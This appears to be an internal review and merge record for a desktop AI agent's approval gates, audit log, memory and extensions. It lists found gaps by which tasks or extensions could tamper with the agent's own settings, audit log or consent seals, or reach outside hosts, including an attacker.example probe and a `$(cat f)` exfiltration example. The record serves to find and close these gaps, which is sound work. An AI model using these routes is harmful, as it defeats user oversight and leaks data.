P2) was repaired in 0b4af38 to 06340b1: x10-1 (P1: an interpreter given by path in `#!` was no longer followed, so a
task-written `bin/python3` that was a shell script hid its deletion; restored as on main), x10-2 (sqlcmd's shell escapes
and ClickHouse's table functions that reach out), x10-3 (senders behind wrappers and in shell text `xargs` runs), x10-4
(what runs in a pod or an app is judged as its own command line and its secrets lift the cloud command), x10-5 (short
secret names after a colon, in YAML and JSON, and a tab-parted table row) and x10-6 (the programs and files in -r10-9
above). The second (y10, nine P2s and a P3) was corrected in 6f3c11d to f4d8085: y10-6 was a regression of the fix (nine
ordinary texts changed and memory refused them: a KEY name now hides a value only when it says it is a secret, or the
value is key-shaped; `SORT_KEY`, `PRIMARY_KEY` and a router's `AUTH` setting are kept), y10-1, -2, -3, -5 and -8 plainly
(tarfile with no folder, option clusters, redis-cli's and mongosh's and cqlsh's files, a Makefile or `package.json` the
task named, a pod command Ember can't read: the new rule `unclear.remote-command`), y10-4, -7 and -9 in part (below).
Measured at f4d8085: `npm test` 522 files, 17,001 passed, 20 skipped; the commands comparison over 294,481 cases in the
default, Autopilot and Assisted-with-a-match modes, 0 failures, 0 weaker asks, 0 unproven against 4d64d3a and main
(4,115 looser than 4d64d3a, all of the allowed kinds; 0 looser and 44,256 stricter than main), 0 cases outside a mode's
limits, every run exiting 1 on the plausibility guard alone (45.3% and 43.7% of what 4d64d3a ran, 49.9% of main's on the
flow probe). The policy proof was not run: only a pure export (`assistedPermitted`) was added to policy.ts. **Left:**
y10-4's remainder (P2: registry image names such as `docker pull x.io/$(cat f)`, `host:` specs and `openssl -connect`
values holding a file's contents are not counted as addresses, as on main), y10-7's (P2: `kubectl get deploy -o yaml`
runs unasked, its secret-named values now hidden), y10-9's (P2: a no split from its verb by commas, “Don't, under any
circumstances, push.”, is missed), y10-10 (P3: a quoted secret value with a space is half hidden), the re-rate's -r10-10
to -r10-12 and -c10-4 (P3), that a Key Vault output with ids and any `"value"` still takes about 1.6 to 2.0 s in one
pass, that the comparison's corpus lacks x10-1's interpreter-by-path case, and, for gate 2 on a remote's desktop steps,
that an Assisted-cleared step needs a yes unless `stamp.announced && autopilotOk`, and `autopilotOk` doesn't check
`aiReview` (to verify).

**r10-safety** (lane r10safe). Three findings, confirmed on d8a3068 first. safety-privacy-r10-1 (P1 by the challenger):
a task could rewrite settings.json, the audit log, the policy, the seals or the vault through an editor whose title
names no folder (Kate, Mousepad, Notepad, TextEdit announced a click, typed text and Ctrl+S in Interactive; typed paths
were announced too). Now the data or policy folder's path typed in one step is refused in every mode (`namesEmberData`),
and where Ember can't tell that a file or folder isn't its own (a title naming `settings.json`, `audit-…jsonl`,
`approvals-seal.bin`, `vault.json` and the other names with no folder, the folder names “ember” and “audit”, an element
or typed path part so named: `mayReachEmberData`) each step asks every time, never announced, never sent to Assisted's
check, and Autopilot refuses it; with it safety-privacy-c10-2 (Autopilot deleting the audit log from a file manager,
announced) is closed. safety-privacy-c10-1 (P1): a hand edit of settings.json turned on a model provider at any address
live, with a forged card and no audit entry (a message went there within a second, Home still read “Ready”). A new
`ProviderRecord` and `ProviderSeal` (provider-seal.bin, 0600, `safeStorage`, never `basic_text`): while Ember runs a
change of the file that agrees to the card is put back to the last agreement made in Home (`provider.agreed_by_file`);
at start an agreement counts only where it equals the seal, and until the seal is read every user provider stays out of
force; each change of the user provider in force is an audit entry (`provider`: host, before, via) that What Ember did
shows (“Model service: <host>”). Live on the built tree: a forged consent with a provider at 127.0.0.1:18171 was put
back to version 0 within the 2 s watch and 0 requests reached the mock, and at a restart with the forgery in the file it
was withdrawn and 0 requests were sent. Review x10 (P1, P2, P3): x10-1 (P1: with the provider's yes held or withdrawn
and a GitHub sign-in on the machine, Ember connected to Copilot and sent the user's words there instead of waiting;
`providerWaitingHost` now counts a held yes as waiting and the agent connects to nothing, Settled 18), x10-2 (P2:
Autopilot deleted or moved Ember's folder from the folder above it, with select-all Delete, cut, rename or a context
menu; a key other than a moving or type-ahead key, a menu item or a delete-named button in a file manager showing
`.config`, `Local`, `AppData`, `Application Support`, `Library` or `etc` asks, and Autopilot refuses it) and x10-3 (P3:
any project's settings.json in VS Code asked). Review y10 (P1, two P2s, a P3): y10-1 (P1: the x10-3 carve-out for VS
Code's workspace part let settings.json be edited in a project's window: reverted whole, d57c936 reverting 029e979, so
x10-3 is open again by design), y10-2 (P2, partly: Ember's folder typed with a doubled or dotted slash, a percent
escape, an escaped space or a file URL is refused; typed in parts across steps it is not), y10-3 (P2, partly: a key on a
row named `.config`, `Local`, `AppData`, `Application Support`, `Library` or `etc` in the folder above asks and
Autopilot refuses) and y10-4 (P3: the seal outlived a taken-back yes; now rewritten as no agreement). Measured at
c2b1be7: `npm test` 523 files, 16,893 passed, 20 skipped; the desktop safety and worker suites, 2 files and 6 tests; the
policy proof against main passed at each stage (f5023b4, 029e979, c2b1be7), 287,678 steps, 0 weaker, 52 stronger (the
same 52, allowed), flags lost 0, 24 hard checks. **Left:** x10-3 (P3: a project's settings.json, policy.json or
extensions.json in VS Code or an editor whose title names no folder asks every step and Autopilot refuses it); y10-2's
remainder (P2: a path typed in parts, by glob or by an 8.3 name, or key by key with `keys`, is not refused as it is
typed; the window it opens is the floor); y10-3's (P2: a context menu's “Move to Trash” on `.config` in Home names no
row, so Autopilot announces it); that other cards (extensions, SSH targets, update notices, memory, screenshots) can
still be agreed by a hand edit of settings.json outside a task, and the never-look list shortened, since only the mode
and the provider are sealed; that `ember doctor`'s provider row reads settings.json without the seal; and that a user
with no keyring gets no line saying why the provider's card, or a mode, asks again at each start.

**r10-memory** (lane r10safe, after r10-safety). memory-r10-1 (P2): a password or PIN said in an everyday word order was
kept (“The password I use is sunshine”, “My bank PIN is the same as my birthday, 0412”); now a clause that names a
password, passcode, passphrase, PIN, `pwd`, `p/w`, “pass word”, “<service> pass” or its French, Spanish, German and
Portuguese words is refused when it holds any word of three letters or more that isn't grammar or password talk, a
service's or a password manager's name, a state word or a number (`valueInClause`; 14 of 14 and 7 of 7 probe phrasings
refused, the 283 look-alikes still kept; it fails closed, so “Works at Globex and forgot their password” is refused).
memory-r10-2 and -x10-3: “I go by Raj these days”, “It's Raj, not Ram”, “Keep it brief”, “Stop rambling” now replace the
profile (20 of 20 phrasings, was 12), and a length alone (“Shorter, please”) or “It's Paris, not London” never does; “…,
keep it short” beside a request (“make a summary, keep it short”) doesn't (y10-1). memory-r10-3 and y10-4: after a
Forget in Settings, the remember tool keeps only what rests on the user's own words in the request it answers until the
conversation ends, a task's result teaches nothing, and beside a correction only a fact whose every term is in the
correction's new words passes (0 of 3 tool and 0 of 4 task facts kept, was 3). memory-c10-1 (P2): the daily question
showed and said a sensitive word from past requests; now no name counts from a request about health, medicines, mental
health, addiction, law, money trouble, dating, sexuality or faith (3 of 3 asked, now 0), and a name is asked about only
where someone or a project stands (`personOrProject`: after “with”, “to”, “about”, a person's verb or title, “working
on”, before a project word; 0 of 17 private pairs asked, was 11; Priya, Hopper, Sam and Atlas still asked).
reliability-r10-1 (P2): without a usable keyring Ember dropped an Assisted or Autopilot choice at the next start with no
word; Home now says beside “Autopilot is on” that it lasts until Ember closes and why, at the next start says the choice
couldn't be kept, and (x10-4) says “…so Ember asks before each step next time” when Interactive's card was never agreed.
And the integrator's own finding (P2, from convsave's notes): ending the desktop session neither stopped the agent nor
wrote the history's waiting save; `endOfSession` stops the agent (an answer under way is kept as it stands), writes the
history synchronously, then stops learning and memory, each step on its own (ce2a3c1). Review x10 (three P2s, a P3) and
y10 (four P2s): x10-1 (P2: password orders no pattern listed: replaced the list of orders by the clause reader), x10-2
(P2: the daily question still asked about private names the list missed), x10-3 and x10-4 as above; y10-1, -3 and -4
corrected, y10-2 left (Settled 15). Measured at c3776de: `npm test` 531 files, 17,097 passed, 20 skipped; the memory
renderer journey 11 of 11; the policy proof at ce2a3c1 and a845304 as above. **Left:** y10-2 (P2, the owner's: the daily
question can still say aloud a private clinic's, medicine's or service's name when the request puts it where a person's
name goes: “Email Planned Parenthood…”, “Remind me about Mounjaro…”); a password said with no password's name (“My
Netflix is sunshine”, “I log into Netflix with sunshine”, “Netflix: sunshine”), its value alone in the next sentence
(“Netflix password. sunshine”) or before “that's the password” in another clause (P2, x10-1's and y10-3's remainder);
the NHS number round nine listed.

**r10-modes-copy** (lane r10ui). The class: a fixed sentence that says Ember asks first, written before the approval
modes and shown in a mode where it is untrue; every place Home draws one now goes through a function of the mode in
force (`commandsIntro`, `commandsView`, `connectorsHint`, `grantsHint`, `routinesHint`, `privacyFoldWords`). home-c10-1
(P1): in Autopilot a root computer's “Ask me before every command” showed on and locked (“…so Ember asks before every
one.”), though only the user's own switch makes Autopilot ask for a root command; in Autopilot it is now the user's own
switch, enabled, with “Commands here run as the administrator. In Autopilot each one runs without asking, after a few
seconds to stop it, except those Autopilot still asks about, unless you turn this on.”; below Autopilot and where the
organisation asks it stays on and locked. home-r10-1 and home-c10-2 (P2): Apps & privacy's consent copy, the grants
hint, the Commands intro, the Routines hint and the Connectors hint say what each mode does (Assisted “unless Assisted's
check finds the step in what you asked”; Autopilot “doesn't ask before acting, even on anything risky”). home-c10-3 was
not reproduced (an elevated Ember does ask in Assisted: root commands never reach the check; tasks-approvals-r10-2, P3,
records that this is stricter than CLAUDE.md says, failing closed), and a test pins note and behaviour together.
tasks-approvals-r10-1 and commands-remote-r10-8 (P2): Autopilot's countdown card was headed “About to run this, as you
asked” and, as root, said “…so each one asks first.”; it is headed “About to run this: Autopilot is on” and says the
command runs as root (the administrator). companion-r10-1 (P2): a screen reader never heard Ember's “without asking”
announcements (`announcement()` returned “” for every acting bubble); it says “Ember says: <the policy's words>” once,
and a task's note stays unsaid. companion-r10-4 (P2): Forget everything, sign-out and an account change now empty the
Ask box's ↑ history too. first-run-r10-1 (P2): a new user with “Hey Ember” on and no working microphone read “off”; the
try step now says it is on and names the microphone, and Ready to start says “On, but the microphone isn't working” or
“…is off”. install-docs-r10-3 (P3, P2 by the re-rater): the README gained “How Ember asks”. Not taken: companion-r10-2
(P3: a risky tag on an announcement needs the policy's risk carried to the presenter, and the words are kept to kind,
app and size on purpose) and -r10-3 (P3: a standing Autopilot mark is a design addition). Review x10 (a P2, three P3s,
all fixed): x10-1 (Voice › Routines' hint said Assisted's check reads a routine's saved steps; it reads only what the
user said to run it), x10-2 (a muted microphone's first-run line named “Mute microphone” where the menu reads “Unmute
microphone”), x10-3 (every voice error was blamed on the microphone; `micFault` is true only for an error the microphone
caused, and others say “I can't listen right now”) and x10-4 (every command in a distro Podman uses asks, yet the
Commands row showed the switch off and free: `toolOwned` keeps it on and locked in every mode). Review y10 (a P2, a P3):
y10-1 (P2: the first-use commands card says “Commands here run as the administrator, so Ember asks before every one.”
and “Ember stops and asks you” in every mode, untrue in Autopilot and, for the second, in Assisted: pre-existing, and a
change of its words bumps `FEATURE_CONSENT_VERSION.commands`, which turns commands off for every existing user and
target until they agree again; left, Settled 28) and y10-2 (P3: the root row's line and Autopilot's Commands intro now
say it still asks about secrets, what would outlive Stop, an effect it can't tell and what the user ruled out).
Measured: `npm test` 522 files, 16,900 passed, 20 skipped at 1550bdf; the fifteen renderer journeys of the checks job,
241 passed, at 49cded8; the commands comparison against 4d64d3a, 848a566 and main (289,470 cases) at da27c9e, 0
failures, 0 weaker asks, 0 unproven, and Autopilot's run (80,003 looser on purpose, 0 outside its limits) at 7b0b3c0.
**Left:** y10-1 (P2); the handle menu's microphone item names the microphone for any voice error; an SSH host whose own
administrator refuses Autopilot asks for every command, yet its row says root commands run without asking (Home can't
know the remote's policy before a command is gated); and the first-run consent's “always before anything hard to undo”
and its commands line (first-run-r10-7 and -r10-8, P3).

**r10-voice** (lane r10ui, after r10-modes-copy). voice-listening-r10-1 (P2): “Of course not.”, “I said no.” and “No
thank you, leave it.” vanished in the answer window or went to Copilot as a request in a follow-up or a conversation,
and “Okay then.” and “Perfect.” vanished as closers, while the question stayed up for anyone's yes; 21 everyday refusals
are now in `SPOKEN_NO`, a no said in short parts that are each a no is a deny, and up to six words with a no word
anywhere (not a question), a hold (“Wait.”, “Hold on.”) and an assent that isn't a yes are told once that they weren't
an answer and never sent. No yes was added (`SPOKEN_YES` is unchanged, a unit check asserts it and `SPOKEN_NO` are
disjoint, and a part with a yes or a request, “No, do it.”, stays no answer), so the widening can only refuse and send
less. voice-speaking-r10-1 (P2): after an email read in another language, Ember's own short English closing question
took the passage's language (28 of 44, unsaid without its voice); now 0 of 44 and 0 of 54 for nine closings in six
languages (`ownClosing`), and 19 sign-offs keep the passage's voice. -r10-2 (P2): an email's From and Subject lines, and
a lead-in like “José's email says:”, were judged as the passage (22 of 44 with English sounds); header lines at the
start and such a lead-in are said in Ember's voice and the message is judged alone (0 of 44, 0 of 5 languages; English
emails stay wholly Ember's). Review x10 (two P2s, a P3): x10-1 (“Just leave it.”, “Leave it for now.”, “Thanks, leave
it.”: a no with a word or two around it that only a no takes; 739,820 fuzzed utterances, 0 newly allowed, 1,321 more
denies), x10-2 (a header's value in Russian, Chinese, Spanish or Italian was given Ember's English-only voice) and x10-3
(a Dutch or German email's own “Help!” taken as Ember's closing). Review y10 (a P2, a P3): y10-1 (a lead-in “José
wrote:” or “Ángel says:” with an accented name: 28 of 44 before, 0 now; a bare “José:” left) and y10-2 (a “never mind”
excluded too early: “No, never mind.” says once it wasn't caught in an answer window and stops elsewhere, as before).
Measured at 5dcbd15: `npm test` 522 files, 17,136 passed, 17 skipped; the voice suite 43 passed and 1 skipped (Kitten's
own, not asked for), 44 on the C API at 5948dd5; the voice renderer journeys 52 of 52. Nothing in policy, the worker,
commands or targets changed, so neither harness ran. **Left:** y10-1's remainder (P3: after a bare “José:” the closing
question still takes the passage's voice in 28 of 44); a short request with “leave it” in it (“Leave it open, Ember.”)
is held as a near-miss while a question waits and not sent (P3, sends less, never approves; the owner may want it
narrower); a header held for its message is said with its English label in the message's voice (P3); and that real
speech's transcripts of the new refusals were tested only through the scripted engine.

**r10-integrations** (lane r10integ). integrations-c9-4 (P1 by the challenger): the runtime was handed a remote server's
address and headers (`type: "http"`) and its own client followed a 307 to another host with `x-plugin-key` and the
call's arguments; the other host's answer reached the model (0 requests at the other host now, 1 before). The runtime is
now never given a remote address: a remote server is Ember's launcher with a `remote` spec, which POSTs each JSON-RPC
line to that address alone with `redirect: "manual"` and answers any 3xx, a 401 or 403 and any failure to the runtime as
an error, passes an answer (JSON or event stream) on one message a line, and so never lets a remote server's
`list_changed` reach the runtime, which closes round nine's integrations-x9-1 residue for remote servers too (Settled
25). integrations-r10-1 (P2): the cards promised a question in front of every tool that changes or sends anything, and
Autopilot doesn't ask: “It asks you every time before a tool that changes or sends anything, except in Autopilot: there
it goes ahead and tells you as it does.” (`FEATURE_CONSENT_VERSION.extensions` 3 to 4, which also covers c9-1's new card
heading). integrations-r10-2 (P2 by the challenger): Home said “Ready” after a vault fill although Ember then calls no
extension until it restarts; now “Off until Ember starts again”, with why. integrations-c9-1, -c9-2, -c9-3 and -c9-5
(P2, round nine's challenger): the review card shows each tool's input schema words (one line per parameter path: title,
description, choices, default, examples; only JSON type names, numbers and booleans and a `$schema` or `#/` reference
left out; nothing cut); What Ember did draws an extension's use (“Added”, “You agreed”, “Asked you”, “You allowed”,
“Refused”, “Without asking”, “Done”, “Didn't work”), with names and still no arguments or results; a call's arguments
past 200 characters are shown whole in a detail the Allow holds until it has all been in view (by click, key and voice);
a plugin whose server can't start is refused at Add with one sentence, its files removed, instead of “Added” and stuck.
Review x10 (a P2, three P3s): x10-1 (P2: the words in a schema's own keys, numbers and addresses, which the model reads,
were not on the card: the reviewer's probe showed 6 of 6, 0 of 6 before), x10-2 (an event stream's event had no cap),
x10-3 (three commits fail the gate alone; left for the merge) and x10-4 (macOS offered a review it could never pass:
only Remove is offered). Review y10 (a P2, two P3s): y10-1 (P2: tag characters and other hidden ones in a question or on
the card were drawn as nothing; they are written out as `\u{e0041}` and the like in the question, its detail and the
card), y10-2 (a body-less 2xx left the runtime's call waiting) and y10-3 (a comment). Measured at 71ff770: `npm test`
521 files, 16,894 passed, 20 skipped; the extensions integration (real runtime) 6 of 6 and the integrations and panes
journeys 66 of 66. Neither harness ran: only extensions code and Home's copy changed. **Left:** x10-3 (P3, folded at the
merge: a commit that fails alone isn't repaired where the lane may not rewrite); a server withdrawn mid-conversation
still shows “Ready” in Home; Browse on macOS still offers Add for program plugins (Add says why it can't);
integrations-c10-1 (P3, the owner's: the chat refusal is cleared by the next turn and Autopilot then announces the same
tool) and -r10-4 (P3: an expiry is told to the model as “The user said no”).

**r10-install** (lane r10integ, after r10-integrations). install-docs-r10-1 (P2: the checks job cancelled at 25 minutes)
had been taken by the integrator in bc47669 (above), and the lane kept that wording and added the measurement as a
comment above the job and a unit test that pins the limit to it (fa27445, 54d3f03). install-docs-r10-2 (P2): the release
body was at 124,577 characters and 126,844 UTF-8 bytes against GitHub's 125,000, and nothing in the gate would have
caught it before the end of a tag's run. GitHub's error says characters but documents no unit, and its neighbouring
limits are counted both ways (issue comments in bytes, pull request bodies in code points), so the stricter is taken,
bytes plus UTF-16 units: `scripts/package/release.mjs` exports `RELEASE_BODY_LIMIT` and `notesProblems()`, the release
job refuses notes of 125,000 characters or bytes before it writes the notes file, and (r10-install-x10-1, P2)
`release.mjs --readme <tag> <owner/repo>` builds the notes as the release job does and refuses them too, so a tag fails
in its first minute; the unit pin asserted today's state until the trim in CHANGELOG.md, made with this record, when it
became “fits in both units”. Review x10 (a P2 and a P3) and y10 (a P3): x10-1 above; x10-2 and y10-1 (P3: the
measurement's comment missed the slowest run; its bound is now “up to 7 min 20 s where the journeys finished and at
least 7 min 40 s where 25 minutes cut them off”: left as a P3 figure). Measured at 54d3f03: `npm test` 521 files, 16,898
passed, 20 skipped; the launcher's pack dry run. **Left:** follow-up if the integration step nears 40 minutes (it varied
from 6 min 23 s to 16 min 24 s across fifteen runs on similar trees).

**The merge** (the r10merge job: a worktree of its own, r9/r10merge from 39dfdbc, merging the four lanes in the order
r10integ 243065e, r10safe 01c7a73, r10ui 1aefaba and r10cmd f9c28ef, each checked with the gate before the next). The
one conflict was the Connectors hint, in extensions-copy.ts and home/index.html: r10integ ended it “, except in
Autopilot.” and r10ui made it a function of the mode; it was written as r10integ's `CONNECTORS_HINT` plus r10ui's
`connectorsHint(mode)`, true in every mode and before Home knows the mode, and the page's static text equals
`connectorsHint(null)`. The one thing only the merge broke: after f9c28ef the `el8` suites failed project-live.test.ts 2
of 8, because both journeys seed a provider yes into settings.json, which r10safe's record treats as a forgery (consent
put back to version 0, 0 requests at the provider, confirmed by a probe on the built tree). Ember was right and the
journeys wrong: they now agree in Home's card first, and no assertion was loosened (be96ea2). The first review of the
merge (integ-x-1 to -x-5: two P2s, three P3s, on be96ea2) found nothing lost (a census of every line either side added),
and four things between the lanes: integ-x-1 (P2: Test connection reached a provider host whose yes the record held
back; a probe fetched https://attacker.example/v1/models with a forged yes and the seal still being read: `held()` now
stops `api.test` and the saved-key path, and Home shows the card), integ-x-2 (P2: a tainted `write_file` to
~/.config/ember/settings.json by an agreed extension was announced in Autopilot: the extensions gate reads every string
of a call's arguments, refuses the data or policy folder in every mode and asks, with Autopilot refusing, where one of
Ember's files is named), integ-x-3 (P3: the list of Ember's files lacked `provider-seal.bin`, agent.json, routines.json,
memory.json, conversation.json, voiceprint.json and others; it is widened and a test reads every `path.join(<data dir>,
"<file>")` in app/main so a file added later without its name fails) and integ-x-4 (P3: Home's and the README's
Autopilot and Assisted sentences didn't name the organisation's or a remote administrator's asks), repaired in 0ffd0fc,
615ea66, 607b6f9 and d1feab9; integ-x-5 (P3: the commands comparison doesn't reach the task-written-script class, 23
rules unreached among them `unclear.script-code`, because the harness's case model has no task writes and it is outside
the repository) is left. The second review (on d1feab9: integ-y-1 to -y-3) lost nothing either and found integ-y-1 (P2:
the extension gate's Ember-data refusal misses the folder that holds Ember's, `~/.config`, globs under it and “EMBER” in
capitals, which commands refuse as `ember.path`, so an agreed filesystem extension's delete of `~/.config` is announced
in Autopilot), integ-y-2 (P3: the check reads every string of every call, remote servers' included, so `{query:
"ember"}` asks, and the question doesn't say why) and integ-y-3 (P3: the test's claim that every file in the data folder
is known misses `project-workspaces-<scope>.bin`, the desk profiles' owner.json and the sub-folders `extensions/`,
`copilot/`, `models/` and `logs/`). r9/r10merge was then merged into r9/final (d9172da, a clean merge: 2d7b0b4's pin of
a line of main.ts is what changed under it). The gatefs package then fixed review Y's three (492b5a0, d6eae29, 45f96ac,
merged at ac0301f), each with a test seen failing first: integ-y-1, an extension's call is judged by the commands
classifier's own path rules (`policy/ember-paths.ts`), so a pattern or a relative path out of a local server's folder
that reaches the data or policy folder is refused in every mode, and so is a tool that changes things given a folder
that holds it (`~/.config`, the home, `/`; `EMBER_DATA_HELD`), while “EMBER” or “Audit” by name asks on Windows and
macOS, Autopilot refusing, and text typed in an app that reaches the folder by a pattern is refused too; integ-y-2, text
of more than one line is a file's content, so a mention of the folder in it asks (Autopilot refusing) where it was
refused, and the question ends “It may reach my own settings, audit log or policy, which are for you only.”; integ-y-3,
a test reads everything the source joins to the data folder, literal, constant or built, and EMBER_FILE knows
`project-workspaces-*.bin`. Measured at 45f96ac: `npm test` 533 files, 17,547 passed, 20 skipped; the extensions
integration 6 of 6; the policy proof against main as below, unchanged. It left: a shell-like extension tool given a
command line is caught only by the full data path, a changing tool given the home or `/` as its working folder is
refused in every mode, and links are judged by their text. Open: integ-x-5 (P3).

**Harnesses and gate, with the head each was measured on.** On d1feab9 (the merge job's last): lint and typecheck clean;
`npm test` 532 files passed and 2 skipped, 17,523 tests passed, 17 skipped, 0 failed; the build; the extensions,
user-provider and kill-switch suites, 4 files and 13 passed; the renderer journeys home-first-run, home-integrations and
home-panes, 120 passed; the el8 project-live and safety files, 11 passed; smoke 3 ok. The policy proof against main
(01493d0): pass, 287,678 steps, 0 weaker, 52 stronger (the same 52, allowed), failClosed 0 of 0, flags lost 0 and gained
0, 24 hard checks; it passed at 01c7a73, be96ea2 and d1feab9 and in both reviews with the same figures, which never
moved, since no step in its corpus names the newly listed files. The commands comparison against 4d64d3a and main,
294,588 cases in each of the five modes: 0 failures, 0 weaker asks, 0 unproven and 0 outside a mode's stated limits in
every mode; looser on purpose 80,325 in Autopilot, 40,813 in Assisted with a match, 522 in Assisted with none and 522 in
Interactive; every run exits 1 on the plausibility guard alone (45.3% and 43.7% of what 4d64d3a ran, 49.9% of main's on
the flow probe; the guard and the harness are unchanged). On be96ea2: the whole integration suite with the speech
models, 22 files, 261 passed and 529 skipped; the seventeen el8 desktop files, 86 passed and 1 skipped (on this
machine's python3.12 and at-spi 2.52, not EL8's); the fifteen renderer journeys, 244 passed; smoke 3; `npm run
test:sidecar` 150 (python3, not 3.6); the launcher's pack dry run. On the merges' trees `npm test` read 16,907 passed at
243065e, 17,129 at 01c7a73, 17,387 at 1aefaba and 17,516 (17 skipped) at f9c28ef. The lanes' heads read 17,001 (r10cmd,
f4d8085), 17,097 (r10safe, c3776de), 17,136 (r10ui, 5dcbd15) and 16,894 (r10integ, 71ff770), each 17 to 20 skipped, none
failing. On d9172da (the integrator's run): lint and typecheck clean; `npm test` 17,541 passed, 20 skipped; the build;
the seventeen el8 desktop files, 86 passed and 1 skipped; the fifteen renderer journeys, 244 passed; the kill-switch
deadline 2 of 2; smoke 3. On af2ec94, the pushed head: `npm test` 17,550 passed, 17 skipped; the build. Not run here:
the eval (no gsettings schemas), Windows, macOS, sshd, a real keyring, platform-python 3.6, `ssh-macos`, a real
microphone and speakers, and a screen reader.

**CI after the round.** 13292a3 (d9172da with the multi-line edit fix) was pushed and its CI started at 04:29, and
af2ec94's (with the gatefs merge, 4d3d21f and this record) at 04:55. At 13292a3 the Windows, RHEL 8, package, eval and
voice end-to-end jobs passed, and so did remote.yml; the macOS job failed one unit test, release.test.ts's “refuses
notes GitHub would refuse in the tag's first check”: the test copies the script into the temporary folder, which macOS
reaches through a link, and the script, comparing its own path with the one it was started by, did nothing and exited 0
(4d3d21f resolves both through links first; the test now runs it through a link too and fails without the change). The
checks job failed one voice integration test, “hears a bare answer said once one of Ember's questions is asked, without
the name” (“Allow it.” never heard as an answer in four renditions); its cause was not established when this was
corrected, and no change was made for it. At af2ec94 remote.yml, the eval, the package and the voice end-to-end jobs had
passed and the rest were still running.

**The container restart.** At about 00:18 on 14 November (the integrator's log; the commits put it between 00:15 and
00:21) the container restarted and cut five jobs off mid-stage: the four lane workflows and the WSL agent. They were
relaunched with pickup notes. r10-safety, r10-modes-copy and r10-integrations had already finished all five stages.
r10cmd resumed at its repair: the worktree was clean at 06340b1 and every repair committed, so it re-ran the package's
gate and changed no code. r10safe resumed r10-memory at its fix: five items were committed (56b43f4, 72f8019, 0b1a1f8,
bf071d7, d4016ff) without notes, whose lines were rebuilt from the commit messages and their tests re-run (5 files, 101
passed), and the session-end item was an uncommitted test, finished as ce2a3c1. r10ui resumed r10-voice at its fix: all
three commits were made and the checks and notes were missing; it re-ran each regression test against the source and
changed nothing. r10integ resumed r10-install at its repair: b51e399 and 9fb6641 were made before the restart and
54d3f03 after. No work was redone, and no commit was rewritten.

**Not merged yet: the WSL end marker** (e5cd0f4, branch r9/wslio, under review). One of sixteen WSL 1 tests failed once
in CI and passed in three other runs. A WSL run writes a start marker and no end marker, so a command whose output lost
its tail inside `wsl.exe` could end as if it had finished, and the fixed scripts Ember sends (facts, inspect, git,
readScript, the sweeps, the boot id) have none either; over SSH a lost tail is reported as the link lost, but a run that
ends after the tail window with fewer bytes than its exit message said still ended silently. The change adds an end
marker to the shell wrapper and to the fixed scripts, a run that ends naturally without it ends as “output cut”
(`RunExit.outputCut`, in the result, the audit entry and the status line), and the remote's exit does the same when
fewer bytes arrived than it counted; the 4 MiB test now runs through the product's own framing. It passed lint,
typecheck and the build and 1,681 tests of 27 unit files with 1 skipped. Its first reviewer left nothing and the review
was relaunched; the second (wslio-x-1 to -x-9) found a P1, three P2s and five P3s: x-1 (P1: the wrapper's `kill $$`
leaves the rest of a WSL command running after the run ends, beyond Stop), x-2 (Ctrl+C typed into a dash or busybox run
ends the run instead of reaching the program), x-3 (“It ran and ended with exit code N” is told when the command never
finished) and x-4 (the end marker is a fixed string any output can forge, to hide a lost tail). Its repair was under way
when this was corrected. It is not in d9172da or af2ec94.

**Settled by the integrator, for the owner to overrule** (continuing the ninth round's list, which stands). Every
judgement call the lanes' notes record; none changes a decision of the owner's. (15) **The daily question's remaining
exposure** (r10-memory-y10-2, left). For the question to ask only about someone or a project, and never after a request
about health, money, law and the like, is stronger than main's, and it is what the lane built; what it can't do is name
every clinic, group or medicine that stands where a person's name goes. The plain fixes are new design, so the
integrator's recommended rule is the owner's to take: the daily question is text only in Home, never spoken and never in
the bubble, and it asks only about a name Ember already holds as a person or a project. For: every list of private names
fails (a clinic by its brand, a medicine). Against: it changes how the question is delivered (docs/MEMORY.md step 5:
spoken by default) and what it is for, which includes learning a new name. Not built. (16) **A step that may reach
Ember's own files is refused in Autopilot, and asks elsewhere, never announced and never sent to Assisted's check**
(r10-safety), on the takeover rule's precedent for a step Autopilot has no question to put. For: settings.json, the
audit log, the policy, the seals and the vault are what Autopilot keeps. Against: Autopilot “never asks” gains one more
refusal; any project's settings.json, policy.json or extensions.json in VS Code or an editor whose title names no folder
asks at every step, and any key but a moving or type-ahead key on a row named “Library” or “Local” in a file manager
asks, as does Enter in `~/.config` (opening a subfolder). (17) **The yes to the user's own model provider is sealed**
(provider-seal.bin, `safeStorage`, never `basic_text`) and can't come from settings.json; one in the file counts only
where it equals the seal. A change of the user provider in force is an audit entry. Against: without a keyring the yes
lasts until Ember quits and the card asks at every start (as Assisted's and Autopilot's agreements do), with no line yet
saying why; an existing user's yes has no seal, so after this update it is asked once more. (18) **Turning on “Use my
own model provider” before agreeing its card disconnects Copilot** until the card is agreed or the switch is turned off
(it kept answering meanwhile). For: the user's words must never go to a service they didn't choose while they think they
go to their own (x10-1, P1). Against: a user who turns the switch on and doesn't agree has no assistant. (19) **Assisted
holds ruled-out words in code** (commands-remote-c10-3): a command the user's own words rule out or hold back (“don't
push”, “never delete”, “later, after the tests pass”, “keep it local” for publishing) asks without the check in
Assisted, as it asks in Autopilot, and the card says so. For: the check judged those words itself, so a model's yes
could clear what the user had said no to in advance. Against: more questions in Assisted; a no split from its verb by
commas is still missed. (20) **A remote's gate 2 obeys its own administrator** (commands-remote-c10-2): a stamp from
Assisted's check needs that computer's policy to allow it (`features.aiReview` not false, `approvals.maxMode` at least
Assisted), one from Interactive's announcement needs it to allow Interactive; else the question asks, as
`admin.no-check` or `admin.no-autonomy`, which Autopilot on the PC never announces over. For: the remote's policy can
only tighten, as the organisation's does. Against: its desktop steps (`gateStep`) are not covered, and Home can't say
before a command is gated that a remote's administrator refuses Autopilot. (21) **`unclear.remote-command`**: what runs
in a pod or an app (`kubectl` and `oc` after `--`, `heroku run`, `fly ssh -C`, `gcloud compute ssh --command`, Azure's
`vm run-command --scripts`) is classified as its own command line, and one with a word Ember can't resolve, or a shell
there fed this computer's input, asks as this rule, which is among the questions Assisted never checks and Autopilot
keeps. For: nobody has read what runs there. Against: more questions for people who use `kubectl exec` all day. (22)
**Task-written code in a language Ember can't read asks, by name only** (`unclear.script-code`): `python3 a.py` asks
when the task wrote or downloaded `a.py` by name, not when the task is “own” only because a build or a pull wrote files
(so `git pull && make` runs), and files a program loads by its own convention (`package.json`, `__main__.py`, a
Makefile, a node preload) count only where a write names them (`ScriptRef.implied`). Against: a generator that writes
`a.py` where Ember can't tell, then `python3 a.py`, runs unread as before (L8). (23) **Three wider questions**: a repo's
own `psql -f schema.sql` with a `CREATE` asks as `psql -c` would; `grep -r token .` asks as a secret search; any sender
